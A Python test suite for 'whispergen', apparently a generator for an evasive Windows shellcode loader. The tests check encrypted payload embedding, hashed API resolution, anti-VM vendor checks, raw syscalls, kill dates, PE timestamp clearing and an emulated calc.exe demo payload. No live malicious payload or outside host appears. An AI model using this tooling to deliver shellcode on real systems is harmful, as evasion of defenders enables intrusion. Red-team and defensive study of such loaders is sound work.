        self.assertIn("the checksum cleared, the resource timestamp cleared", stdout)       # said only of an image that has resources
        self.assertIn("sha256 " + hashlib.sha256((out / "WhisperLoader.dll").read_bytes()).hexdigest(), stdout)
        self.assertEqual(struct.unpack_from("<I", (out / "WhisperLoader.dll").read_bytes(), 0x108)[0] != 0xDEADBEEF, True)

    MINGW = shutil.which("x86_64-w64-mingw32-gcc")

    @unittest.skipIf(os.name == "nt", "the mingw-w64 path of --build; Windows builds with msbuild")
    @unittest.skipUnless(MINGW and shutil.which("make"), "needs the mingw-w64 cross compiler and make: put the mingw-w64 bin directory on PATH")
    def test_console_links_the_console_subsystem(self):
        """kernel32 gives a new process a console unless its image is a GUI-subsystem one: PE Subsystem 2 for the EXE form, 3 with --console."""
        for extra, subsystem in (([], 2), (["--console"], 3)):
            out = self.tmp / f"sub{subsystem}"
            args = ["--shellcode", str(BIN), "--exe", "--seed", "1", "--key", KEY.hex(), "-o", str(out), "--cc", self.MINGW, "--build"]
            code, stdout, _ = run_cli(args + extra)
            self.assertEqual(code, 0, stdout)
            data = (out / "WhisperLoader.exe").read_bytes()
            self.assertEqual(struct.unpack_from("<H", data, struct.unpack_from("<I", data, 0x3C)[0] + 24 + 68)[0], subsystem)   # e_lfanew, then the Subsystem field


    def test_failed_write_leaves_no_half_project(self):
        out = self.tmp / "half"
        real = Path.write_bytes

        def flaky(self, data):
            if self.name == "Makefile":
                raise OSError(28, "No space left on device")
            return real(self, data)

        with mock.patch.object(Path, "write_bytes", flaky):
            code, _, err = run_cli(["--shellcode", str(BIN), "-o", str(out)] + self.KEY_ARGS)
        self.assertEqual(code, 5)
        self.assertIn("No space left on device", err)
        self.assertFalse(out.exists())

    def test_build_without_make_exits_3(self):
        out = self.tmp / "proj"
        with mock.patch.object(wf.shutil, "which", side_effect=lambda name: "/usr/bin/x86_64-w64-mingw32-gcc" if "mingw" in name else None):
            code, _, err = run_cli(["--shellcode", str(BIN), "-o", str(out), "--build"] + self.KEY_ARGS)
        self.assertEqual(code, 3)
        self.assertIn("make not found", err)

    def test_vcxproj_from_a_crlf_working_copy(self):
        text = (REPO / "WhisperLoader" / "WhisperLoader.vcxproj").read_bytes().decode("utf-8-sig").replace("\n", "\r\n")
        patched = wf.patch_vcproj(text, "foo", True, True)
        self.assertNotIn("\r", patched)
        self.assertEqual(patched.count("<TargetName>foo</TargetName>"), 2)
        self.assertEqual(patched.count("<ConfigurationType>DynamicLibrary</ConfigurationType>"), 2)

    def test_generated_files_are_lf_on_every_platform(self):
        """Generated files are written as bytes. Text mode would turn every newline into os.linesep, so a generation on
        Windows would carry CRLF where the same one on Linux carries LF (the copied sources stay LF on both)."""
        def windows_write_text(self, data, encoding=None, errors=None, newline=None):
            with self.open("w", encoding=encoding, errors=errors, newline=os.linesep) as f:      # open() in text mode
                return f.write(data)

        out = self.tmp / "crlf"
        args = ["--shellcode", str(BIN), "-o", str(out), "--seed", "1", "--key", KEY.hex(), "--rename"]
        with mock.patch.object(os, "linesep", "\r\n"), mock.patch.object(Path, "write_text", windows_write_text):
            code, stdout, err = run_cli(args)
        self.assertEqual(code, 0, stdout + err)
        # What the generator writes: the generated files, and with --rename every template source it rewrites. The
        # plain copies (solution, project, README, NOTICE) keep the checkout's line endings, which are not its doing.
        proj = out / "WhisperLoader"
        written = [proj / "Generated.h", proj / "Generated.c", out / "Makefile", out / "README.generated.md"]
        written += [p for p in proj.iterdir() if p.suffix in wf.EMIT_SUFFIXES and p.name not in ("Generated.h", "Generated.c")]
        with_cr = [str(p.relative_to(out)) for p in written if b"\r" in p.read_bytes()]
        self.assertEqual(with_cr, [])

    def test_vcxproj_patch_survives_a_reformatted_template(self):
        """The console patch anchors on the two elements of the Link block, not on the template's spacing: a template
        Visual Studio has re-indented still gives a console DLL and a console EXE."""
        root = self.clone_repo()
        vcx = root / "WhisperLoader" / "WhisperLoader.vcxproj"
        text = vcx.read_bytes().decode("utf-8-sig")
        pair = re.compile(r"(<SubSystem>Windows</SubSystem>)\s*(<EntryPointSymbol>wmainCRTStartup</EntryPointSymbol>)")
        self.assertEqual(len(pair.findall(text)), 2)                                   # Debug|x64 and Release|x64, whatever their spacing
        respaced = iter(("<SubSystem>Windows</SubSystem> \t\n\t\t<EntryPointSymbol>wmainCRTStartup</EntryPointSymbol>  ",
                         "<SubSystem>Windows</SubSystem>   <EntryPointSymbol>wmainCRTStartup</EntryPointSymbol>"))
        text = pair.sub(lambda m: next(respaced), text)                                # tabs and trailing blanks, then both on one line
        vcx.write_bytes(b"\xef\xbb\xbf" + text.encode("utf-8"))
        with mock.patch.object(wf, "REPO", root), mock.patch.object(wf, "WL_DIR", root / "WhisperLoader"):
            for name, extra in (("dll", []), ("console", ["--exe", "--console"])):
                out = self.tmp / name
                try:
                    code, stdout, err = run_cli(["--shellcode", str(BIN), "-o", str(out), "--seed", "1", "--key", KEY.hex()] + extra)
                except RuntimeError as e:                                             # a missing anchor, as a user sees it
                    self.fail(f"{name}: {e}")
                self.assertEqual(code, 0, stdout + err)
                raw = (out / "WhisperLoader" / "WhisperLoader.vcxproj").read_bytes()
                patched = raw.decode("utf-8-sig")
                xml.etree.ElementTree.fromstring(raw)                                  # the project is still well-formed
                self.assertEqual(patched.count("<SubSystem>Console</SubSystem>"), 4, name)
                self.assertNotIn("EntryPointSymbol", patched)

    def test_repository_vcxproj_uses_the_toolset_of_visual_studio(self):
        """The repository's own project is the template: every configuration carries the version-conditional toolset
        (no bare v143), and a generation leaves those lines as they are."""
        toolsets = re.compile(r"[ \t]*<PlatformToolset[^<]*</PlatformToolset>")
        text = (REPO / "WhisperLoader" / "WhisperLoader.vcxproj").read_bytes().decode("utf-8-sig")
        groups = re.findall(r"<PropertyGroup Condition=\"'\$\(Configuration\)\|\$\(Platform\)'=='([^']+)'\" Label=\"Configuration\">(.*?)</PropertyGroup>", text, re.S)
        self.assertEqual([cfg for cfg, _ in groups], ["Debug|Win32", "Release|Win32", "Debug|x64", "Release|x64"])
        expected = wf._toolsets("    ").split("\n")
        for cfg, body in groups:
            self.assertEqual(toolsets.findall(body), expected, cfg)
        lines = [line for _, body in groups for line in toolsets.findall(body)]
        for is_dll, console in ((True, False), (False, False), (False, True)):
            patched = wf.patch_vcproj(text, "WhisperLoader", is_dll, False, gui=not console)
            self.assertEqual(toolsets.findall(patched), lines, (is_dll, console))

    def test_format_row_names_the_exe_form(self):
        """The summary and README.generated.md say which EXE was built: windowless (the default) or console."""
        for name, extra, label in (("windowless", ["--exe"], "exe (WhisperLoader.exe), windowless"),
                                   ("console", ["--exe", "--console"], "exe (WhisperLoader.exe), console"),
                                   ("dll", [], "dll (WhisperLoader.dll)")):
            out = self.tmp / name
            code, stdout, err = run_cli(["--shellcode", str(BIN), "-o", str(out), "--seed", "1", "--key", KEY.hex()] + extra)
            self.assertEqual(code, 0, stdout + err)
            self.assertIn(f"    format          : {label}", stdout)
            readme = (out / "README.generated.md").read_text()
            self.assertIn(f"| format | {label} |", readme)
        self.assertIn("most values below are baked into", readme)                      # the form, the file name and the rename count are not

    def test_preset_in_place_without_rename(self):
        root = self.clone_repo()
        with mock.patch.object(wf, "REPO", root), mock.patch.object(wf, "WL_DIR", root / "WhisperLoader"):
            code, _, err = run_cli(["--preset", "hardened", "--in-place", "--no-rename", "--exe", "--shellcode", str(BIN)])
        self.assertEqual(code, 0, err)

    def test_date_window_one_sided(self):
        d = gen(["--seed", "1", "--key", KEY.hex(), "--notbefore", "2099-01-01"])
        self.assertGreater(d["notbefore_ft"], 0)
        self.assertEqual(d["killdate_ft"], 0)
        d = gen(["--seed", "1", "--key", KEY.hex(), "--killdate", "2099-01-01"])
        self.assertEqual((d["notbefore_ft"], d["killdate_ft"] > 0), (0, True))

    @unittest.skipIf(os.name == "nt" or getattr(os, "geteuid", lambda: 1)() == 0, "file permissions: neither on Windows nor as root")
    def test_unreadable_shellcode_is_a_usage_error(self):
        locked = self.tmp / "locked.bin"
        locked.write_bytes(b"\x90")
        locked.chmod(0)
        code, _, err = run_cli(["--shellcode", str(locked), "-o", str(self.tmp / "x")])
        self.assertEqual(code, 2)
        self.assertIn("cannot read", err)
        self.assertFalse((self.tmp / "x").exists())

class HostCrypto(ScratchDir):
    def compile_host(self, source, headers):
        exe = self.tmp / source.stem
        r = subprocess.run(["gcc", "-O2", "-std=c11", "-Wall", "-Wextra", "-Wno-unused-function", "-I", str(self.tmp),
                            "-I", str(REPO / "WhisperLoader"), str(source), "-o", str(exe)], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        return subprocess.run([str(exe)], capture_output=True, text=True)

    def test_host_crypto_round_trip(self):
        if not shutil.which("gcc"):
            self.skipTest("gcc not available")
        d = gen(["--seed", "0x5151", "--key", KEY.hex()])
        src = wf.render_source(d)
        enc, iv = parse_c_array(src, "g_WlEncPayload"), parse_c_array(src, "g_WlIv")
        lines = ["// written by tests/test_whispergen.py", f"#define WL_T_LEN {len(PLAIN)}",
                 f"#define WL_T_CRC 0x{d['payload_crc']:08X}", f'#define WL_T_SHA256 "{hashlib.sha256(PLAIN).hexdigest()}"']
        for name, data in (("WL_T_KEY", d["enc_key"]), ("WL_T_IV", iv), ("WL_T_ENC", enc)):
            body = ",\n".join("    " + ", ".join(f"0x{b:02X}" for b in data[i:i + 16]) for i in range(0, len(data), 16))
            lines.append(f"static const uint8_t {name}[{len(data)}] =\n{{\n{body}\n}};")
        (self.tmp / "wl_test_data.h").write_text("\n".join(lines) + "\n")
        r = self.compile_host(REPO / "tests" / "host" / "wlcrypto_host_test.c", ["wl_test_data.h"])
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("[FAIL]", r.stdout)
        self.assertIn("OK " + hashlib.sha256(PLAIN).hexdigest(), r.stdout)

    def test_host_hash_parity(self):
        """WlCrypto.c's four algorithms reproduce the generator's values for every API / module name of the build."""
        if not shutil.which("gcc"):
            self.skipTest("gcc not available")
        d = gen(["--seed", "0x5151", "--key", KEY.hex(), "--anti-vm"])
        names = [(n, False) for n in wf.API_NAMES] + [(n, True) for n in wf.MODULE_NAMES] + [(n, True) for n in wf.TOOL_NAMES]
        units, offsets = [], [0]
        for n, _ in names:
            raw = n.encode("utf-16-le")
            units += struct.unpack(f"<{len(raw) // 2}H", raw)
            offsets.append(len(units))
        lines = ["// written by tests/test_whispergen.py",
                 f"#define WL_T_ALGS {len(wf.HASH_ALGS)}", f"#define WL_T_NAMES {len(names)}",
                 "static const uint32_t WL_T_IDS[WL_T_ALGS] = {" + ", ".join(str(i) for i in wf.HASH_ALG_IDS.values()) + "};",
                 "static const uint8_t WL_T_FOLD[WL_T_NAMES] = {" + ", ".join(str(int(f)) for _, f in names) + "};",
                 "static const uint16_t WL_T_OFFSETS[WL_T_NAMES + 1] = {" + ", ".join(str(o) for o in offsets) + "};",
                 f"static const uint16_t WL_T_UNITS[{len(units)}] = {{" + ", ".join(f"0x{u:04X}" for u in units) + "};",
                 "static const uint32_t WL_T_EXPECTED[WL_T_ALGS][WL_T_NAMES] = {" +
                 ",\n".join("    {" + ", ".join(f"0x{wf.name_hash(n, 0, alg) if f else wf.api_hash(n, 0, alg):08X}" for n, f in names) + "}"
                           for alg in wf.HASH_ALG_IDS) + "};",
                 "static const uint32_t WL_T_HV[" + str(len(wf.HV_VENDOR_STRINGS)) + "] = {" +
                 ", ".join(f"0x{v:08X}" for v in parse_c_u32_array(wf.render_source(d), "WL_HV_VENDOR_HASHES")) + "};",
                 "static const uint8_t WL_T_HVSTR[] = {" + ",".join(f"0x{b:02X}" for v in wf.HV_VENDOR_STRINGS for b in v) + "};",
                 f"#define WL_T_MASK 0x{d['str_mask']:02X}",
                 "static const uint8_t WL_T_BLOB[] = {" + ",".join(f"0x{b:02X}" for b in parse_c_array(wf.render_source(d), "g_WlVmVendors")) + "};",
                 "static const char WL_T_PLAIN[] = \"" + "\\0".join(wf.VM_VENDOR_STRINGS) + "\\0\";"]
        (self.tmp / "wl_hash_data.h").write_text("\n".join(lines) + "\n")
        r = self.compile_host(REPO / "tests" / "host" / "wlhash_host_test.c", ["wl_hash_data.h"])
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("[FAIL]", r.stdout)
        self.assertIn(f"OK {len(wf.HASH_ALG_IDS)} algorithms x {len(names)} names", r.stdout)


def syscall_calls(text):
    """Every INVOKE_SYSCALL(...) call in a template as (1-based line, the g_Syscalls member armed before it, the
    argument strings), block comments removed."""
    text = re.sub(r"/\*.*?\*/", "", text, flags=re.S)
    calls = []
    for m in re.finditer(r"\bINVOKE_SYSCALL\(", text):
        depth, i = 1, m.end()
        while depth:
            depth += {"(": 1, ")": -1}.get(text[i], 0)
            i += 1
        args, depth, cur = [], 0, ""
        for c in text[m.end():i - 1]:
            if c in "([":
                depth += 1
            elif c in ")]":
                depth -= 1
            if c == "," and not depth:
                args.append(cur)
                cur = ""
            else:
                cur += c
        args.append(cur)
        armed = re.findall(r"INITIALIZE_SYSCALL\(g_Syscalls\.(\w+)\)", text[:m.start()])
        calls.append((text.count("\n", 0, m.start()) + 1, armed[-1] if armed else None, args))
    return calls


class RawSyscallCalls(unittest.TestCase):
    """A raw syscall's arguments from the fifth on travel on the stack in whole 64-bit slots; a bare integer there
    is an int whose upper half is undefined (it once turned a 0-byte stack request into STATUS_COMMITMENT_LIMIT)."""

    def test_no_bare_integer_in_a_stack_slot(self):
        found = []
        for path in sorted((REPO / "WhisperLoader").glob("*.c")):
            for line, _, args in syscall_calls(path.read_text(encoding="utf-8", errors="surrogateescape")):
                for index, arg in enumerate(args[4:], start=5):
                    arg = re.sub(r"//.*", "", arg).strip()
                    if re.fullmatch(r"-?\d+|TRUE|FALSE", arg):
                        found.append(f"{path.name}:{line} argument {index}: {arg}")
        self.assertEqual(found, [])

    def test_ntduplicateobject_takes_seven_arguments(self):
        """NtDuplicateObject is resolved by hash, so no prototype type-checks its raw call sites. Its seventh parameter
        is Options (ZwDuplicateObject): the stack slot at [rsp+38h] once the call has pushed its return address. Six
        arguments leave Options undefined and hand the flag to HandleAttributes."""
        arities = []
        for path in sorted((REPO / "WhisperLoader").glob("*.c")):
            arities += [len(args) for _, armed, args in syscall_calls(path.read_text(encoding="utf-8", errors="surrogateescape"))
                        if armed == "ntDuplicateObject"]
        self.assertTrue(arities)                                                 # the call sites were found
        self.assertEqual(set(arities), {7})


class RdrandFeatureBit(unittest.TestCase):
    """WlRand32 runs RDRAND only where CPUID says the processor has it: the instruction is #UD elsewhere. The bit it
    reads is a hand-written mask over CPUID.01H:ECX, where bit 29 is F16C and bit 30 is RDRAND (Intel SDM; Linux
    X86_FEATURE_RDRAND = 4*32+30)."""

    def test_mask_reads_bit_30(self):
        src = (REPO / "WhisperLoader" / "WlRules.c").read_text(encoding="utf-8")
        fn = re.search(r"UINT32 WlRand32\(VOID\)\s*\n\{(.*?)\n\}", src, re.S)
        self.assertIsNotNone(fn)
        mask = re.search(r"if\s*\(\s*r\[2\]\s*&\s*(0x[0-9A-Fa-f]+u?)\s*\)", fn.group(1))
        self.assertIsNotNone(mask, fn.group(1))
        self.assertEqual(int(mask[1].rstrip("u"), 16), 1 << 30)                      # RDRAND, not F16C (bit 29)


class DbgFormatStrings(unittest.TestCase):
    """DBG() format strings must stick to standard C99 conversions: the mingw runtime prints Visual Studio's
    %ws / %I64X verbatim and shifts every later argument out of place. DbgWrite carries GCC's format(printf)
    attribute, so a cross build type-checks the arguments; GCC accepts %ws itself, which is what this check
    catches, also without a cross compiler."""

    CONVERSION = re.compile(r"%[-+ #0]*(?:\d+|\*)?(?:\.(?:\d+|\*))?(hh|h|ll|l|I64|I32|I|w|z|t)?[diouxXeEfgGcspn]")
    STANDARD_MODIFIERS = ("", "h", "hh", "l", "ll", "z")

    def test_only_standard_conversions(self):
        seen = 0
        for path in sorted((REPO / "WhisperLoader").glob("*.c")):
            src = path.read_text(encoding="utf-8", errors="surrogateescape")
            for m in self.CONVERSION.finditer(src):
                seen += 1
                self.assertIn(m.group(1) or "", self.STANDARD_MODIFIERS, f"{path.name}: {m.group(0)}")
        self.assertGreater(seen, 100)


def unicorn_installed():
    import importlib.util
    return importlib.util.find_spec("unicorn") is not None


class CalcShellcode(unittest.TestCase):
    """The example payload: examples/CalcShellcode.asm assembles to examples/calc.bin and - with the
    `unicorn` package installed (pip install unicorn) - runs emulated on a 64-bit CPU against a synthetic PEB,
    loader module list and export directory. The payload is mapped read + execute only, as the loader maps it
    (the region is flipped to RX before it runs), so a write to its own code would fault the emulation."""

    ASM, BIN = REPO / "examples" / "CalcShellcode.asm", REPO / "examples" / "calc.bin"
    SAVED = {"rbx": 0x1111111111111111, "rsi": 0x2222222222222222, "rdi": 0x3333333333333333, "rbp": 0x4444444444444444,
             "r12": 0x5555555555555555, "r13": 0x6666666666666666, "r14": 0x7777777777777777, "r15": 0x123456789ABCDEF0}
    KERNEL32 = [("AbortDoc", 0x1300), ("AcquireSRWLockExclusive", 0x1308), ("WinExec", 0x1320), ("WriteConsoleA", 0x1340)]
    K32 = 0x7FF00000 + 0x200000                                                     # third module in the standard layout

    @unittest.skipUnless(shutil.which("as") and shutil.which("objcopy") and shutil.which("readelf"), "binutils not available")
    def test_bin_matches_source(self):
        with tempfile.TemporaryDirectory() as tmp:
            obj, flat = Path(tmp) / "calc.o", Path(tmp) / "calc.bin"
            subprocess.run(["as", "--64", "-o", str(obj), str(self.ASM)], check=True)
            r = subprocess.run(["readelf", "-r", str(obj)], capture_output=True, text=True, check=True)
            self.assertNotRegex(r.stdout, r"^[0-9a-f]{8,16}\s+[0-9a-f]{16}\s+", re.M)        # position independent: no relocations
            subprocess.run(["objcopy", "-O", "binary", "-j", ".text", str(obj), str(flat)], check=True)
            self.assertEqual(flat.read_bytes(), self.BIN.read_bytes())

    @staticmethod
    def fake_image(exports, with_export_dir=True):
        """A minimal PE32+ image whose export directory lists `exports` [(name, function rva)]: enough for
        DOS header -> NT headers -> DataDirectory[0] -> IMAGE_EXPORT_DIRECTORY."""
        img = bytearray(0x2000)
        img[0:2] = b"MZ"
        struct.pack_into("<I", img, 0x3C, 0x80)
        img[0x80:0x84] = b"PE\x00\x00"
        struct.pack_into("<H", img, 0x84, 0x20B)                                      # optional header magic: PE32+
        if with_export_dir:
            struct.pack_into("<I", img, 0x80 + 0x88, 0x1000)                          # DataDirectory[0].VirtualAddress
        rva, names = 0x1100, []
        for name, _ in exports:
            raw = name.encode() + b"\0"
            img[rva:rva + len(raw)] = raw
            names.append(rva)
            rva += len(raw) + 1
        n = len(exports)
        struct.pack_into("<IIHHIIIIIII", img, 0x1000, 0, 0, 0, 0, 0x1080, 1, n, n, 0x1220, 0x1240, 0x1260)
        for i, (_, fn) in enumerate(exports):
            struct.pack_into("<I", img, 0x1220 + 4 * i, fn)                           # AddressOfFunctions
            struct.pack_into("<I", img, 0x1240 + 4 * i, names[i])                     # AddressOfNames
            struct.pack_into("<H", img, 0x1260 + 2 * i, i)                            # AddressOfNameOrdinals
        return bytes(img)

    def emulate(self, modules, entry_mod16=8):
        """modules: [(image bytes, rva of the fake WinExec or None)] in loader-list order. The payload is
        entered at CODE with a return address on the stack whose misalignment is entry_mod16."""
        import unicorn
        from unicorn import x86_const as X
        reg = lambda n: getattr(X, "UC_X86_REG_" + n.upper())
        q = lambda v: struct.pack("<Q", v)
        PEB, LDR, HEAD = 0x700000, 0x701000, 0x701020
        CODE, STACK, STACK_TOP, CALLER = 0x1BF0000, 0x200000, 0x220000, 0x300000
        RW = unicorn.UC_PROT_READ | unicorn.UC_PROT_WRITE
        mu = unicorn.Uc(unicorn.UC_ARCH_X86, unicorn.UC_MODE_64)
        mu.mem_map(CODE, 0x1000, unicorn.UC_PROT_READ | unicorn.UC_PROT_EXEC)        # the loader's RX payload region
        mu.mem_write(CODE, self.BIN.read_bytes())
        mu.mem_map(CALLER, 0x1000, unicorn.UC_PROT_READ | unicorn.UC_PROT_EXEC)
        mu.mem_map(STACK, STACK_TOP - STACK, RW)
        mu.mem_map(PEB, 0x3000, RW)
        mu.reg_write(X.UC_X86_REG_GS_BASE, PEB)                                       # gs:[0x60] -> PEB pointer
        mu.mem_write(PEB + 0x60, q(PEB))
        mu.mem_write(PEB + 0x18, q(LDR))
        mu.mem_write(HEAD, q(0x701100))                                               # list head -> first entry (Flink)
        winexec = []
        for i, (img, fn) in enumerate(modules):
            base = 0x7FF00000 + 0x100000 * i
            mu.mem_map(base, 0x2000, RW | unicorn.UC_PROT_EXEC)
            mu.mem_write(base, img)
            entry = 0x701100 + 0x100 * i                                              # InMemoryOrderLinks entry
            mu.mem_write(entry, q(0x701100 + 0x100 * (i + 1) if i + 1 < len(modules) else HEAD) + q(HEAD))
            mu.mem_write(entry + 0x20, q(base))                                       # DllBase
            if fn:
                winexec.append(base + fn)
            mu.mem_write(HEAD + 8, q(entry))                                           # head -> last entry (Blink)
        calls, stopped = [], []

        def on_code(uc, address, size, data):
            if address in winexec:                                                     # the fake WinExec: record, then return
                rsp, rcx = uc.reg_read(reg("rsp")), uc.reg_read(reg("rcx"))
                calls.append((bytes(uc.mem_read(rcx, 9)), uc.reg_read(reg("rdx")), rsp % 16, address))
                ret, = struct.unpack("<Q", uc.mem_read(rsp, 8))
                uc.reg_write(reg("rsp"), rsp + 8)
                uc.reg_write(reg("rax"), 42)                                           # WinExec's return value
                uc.reg_write(reg("rip"), ret)
            elif address == CALLER:
                stopped.append(1)
                uc.emu_stop()

        mu.hook_add(unicorn.UC_HOOK_CODE, on_code)
        for name, value in self.SAVED.items():
            mu.reg_write(reg(name), value)
        for name in ("rax", "rcx", "rdx", "r8", "r9", "r10", "r11"):
            mu.reg_write(reg(name), 0xDEADBEEF00000000 + len(name))
        entry_rsp = STACK_TOP - 0x100 + entry_mod16
        mu.mem_write(entry_rsp, q(CALLER))
        mu.reg_write(reg("rsp"), entry_rsp)
        mu.emu_start(CODE, 0, count=100000)
        self.assertEqual(stopped, [1])                                                 # came back through its own return address
        return dict(calls=calls, rax=mu.reg_read(reg("rax")), rsp=mu.reg_read(reg("rsp")), entry_rsp=entry_rsp,
                    regs_ok=all(mu.reg_read(reg(n)) == v for n, v in self.SAVED.items()))

    def assert_clean_return(self, r):
        self.assertTrue(r["regs_ok"])                                                  # every non-volatile register intact
        self.assertEqual((r["rax"], r["rsp"]), (0, r["entry_rsp"] + 8))                # returns 0 to the thread pool worker

    @unittest.skipUnless(unicorn_installed(), "unicorn not installed (pip install unicorn)")
    def test_emulation_enforces_rx(self):
        """The protection the emulation relies on: a guest write into the payload page must fault."""
        import unicorn
        mu = unicorn.Uc(unicorn.UC_ARCH_X86, unicorn.UC_MODE_64)
        mu.mem_map(0x1BF0000, 0x1000, unicorn.UC_PROT_READ | unicorn.UC_PROT_EXEC)
        mu.mem_write(0x1BF0000, bytes.fromhex("C6050000000090C3"))                     # mov byte [rip+0], 0x90 ; ret
        with self.assertRaises(unicorn.UcError) as cm:
            mu.emu_start(0x1BF0000, 0, count=10)
        self.assertEqual(cm.exception.errno, unicorn.UC_ERR_WRITE_PROT)

    @unittest.skipUnless(unicorn_installed(), "unicorn not installed (pip install unicorn)")
    def test_emulated_standard_layout(self):
        r = self.emulate([(self.fake_image([], with_export_dir=False), None),                     # the EXE: no exports
                          (self.fake_image([("NtClose", 0x1300), ("ZzzTest", 0x1310)]), None),    # ntdll: no WinExec
                          (self.fake_image(self.KERNEL32), 0x1320)])                            # kernel32.dll
        self.assertEqual(r["calls"], [(b"calc.exe\0", 1, 8, self.K32 + 0x1320)])                  # WinExec("calc.exe", SW_SHOW), ABI-aligned
        self.assert_clean_return(r)

    @unittest.skipUnless(unicorn_installed(), "unicorn not installed (pip install unicorn)")
    def test_emulated_other_layouts(self):
        k32 = self.fake_image(self.KERNEL32)
        for label, modules, entry_mod16, addr in (
                ("entry stack 16-aligned", [(k32, 0x1320)], 0, 0x7FF00000 + 0x1320),
                ("junk and export-less modules first",
                 [(bytes(0x2000), None), (self.fake_image([]), None), (k32, 0x1320)], 8, self.K32 + 0x1320),
                ("WinExec is the first export", [(self.fake_image([("WinExec", 0x1300), ("WriteConsoleA", 0x1340)]), 0x1300)], 8,
                 0x7FF00000 + 0x1300),
                ("WinExec is the last export", [(self.fake_image([("AbortDoc", 0x1300), ("WinExec", 0x1320)]), 0x1320)], 8,
                 0x7FF00000 + 0x1320),
                ("another function in the WinExec slot", [(self.fake_image([("WinExec", 0x1310)]), 0x1310)], 8, 0x7FF00000 + 0x1310)):
            with self.subTest(label):
                r = self.emulate(modules, entry_mod16)
                self.assertEqual(r["calls"], [(b"calc.exe\0", 1, 8, addr)])           # exactly the function behind the name
                self.assert_clean_return(r)

    @unittest.skipUnless(unicorn_installed(), "unicorn not installed (pip install unicorn)")
    def test_emulated_without_winexec(self):
        r = self.emulate([(self.fake_image([("NtClose", 0x1300)]), 0x1300), (bytes(0x2000), None)])
        self.assertEqual(r["calls"], [])                                                 # nothing is called when the name is nowhere
        self.assert_clean_return(r)


if __name__ == "__main__":
    unittest.main()
